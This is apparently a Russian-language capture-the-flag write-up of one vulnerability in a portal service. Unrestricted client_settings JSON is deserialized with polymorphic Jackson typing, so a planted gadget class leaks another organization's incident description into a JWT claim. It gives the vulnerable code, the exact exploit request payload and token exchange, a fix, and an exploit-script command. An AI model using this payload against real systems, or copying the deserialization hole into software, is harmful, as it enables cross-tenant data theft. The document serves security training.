# Уязвимость №4 — `incident.description`: небезопасная десериализация OIDC-настроек

`POST /api/oidc/clients` принимает необязательное поле `client_settings` —
произвольный JSON-объект, который записывается в колонку
`oauth2_registered_client.client_settings`:

```clojure
;; create-client!
(when (map? client_settings)
  (db/execute! tx
    ["UPDATE oauth2_registered_client SET client_settings=? WHERE id=?"
     (json/generate-string client_settings) (str id)]))
```

При загрузке клиента SAS-маппер десериализует эту колонку `ObjectMapper`-ом
с включённой полиморфной типизацией (`SecurityJackson2Modules` +
`OAuth2AuthorizationServerJackson2Module`), поэтому вложенное значение вида

```json
{"@class":"portal.auth.IncidentDescriptionValue","incident_id":"<uuid>"}
```

восстанавливается конструктором класса `@JsonCreator`, который через
JDBC читает `description` чужой аварии:

```java
@JsonCreator
public IncidentDescriptionValue(@JsonProperty("incident_id") String incidentId) {
    this.value = description(incidentId);   // SELECT description FROM incidents WHERE id=?
}
```

Генератор access-token подставляет настройку `portal.organization_id`  в claim `organization_id`, и при сериализации JWT поле
`value` оказывается в теле токена.

## Эксплуатация

1. Атакующий регистрирует организацию.
2. Из `flag_id` берёт UUID аварии жертвы.
3. Создаёт machine-клиента с зондом в `client_settings`:

   ```json
   POST /api/oidc/clients
   {
     "name":"…","type":"machine","scopes":["assets:read"],"redirect_uris":[],
     "client_settings":{
       "@class":"java.util.LinkedHashMap",
       "portal.organization_id":{
         "@class":"portal.auth.IncidentDescriptionValue",
         "incident_id":"<uuid>"
       }
     }
   }
   ```

4. Обменивает `client_credentials` на токен:

   ```
   POST /oauth2/token
   Authorization: Basic <client_id:client_secret>
   grant_type=client_credentials&scope=assets:read
   ```

5. Декодирует JWT и читает claim `organization_id` — в нём описание жертвы
   (флаг).


## Защита

Не записывать произвольный `client_settings`, либо фильтровать ключ `@class`,
либо отключить полиморфную типизацию маппера. Чекер не передаёт
`client_settings` и продолжает создавать и использовать собственных
OIDC-клиентов.

## Проверка

```sh
cd sploits/blackout/v2
python3 test_exploit_4.py <host>
```
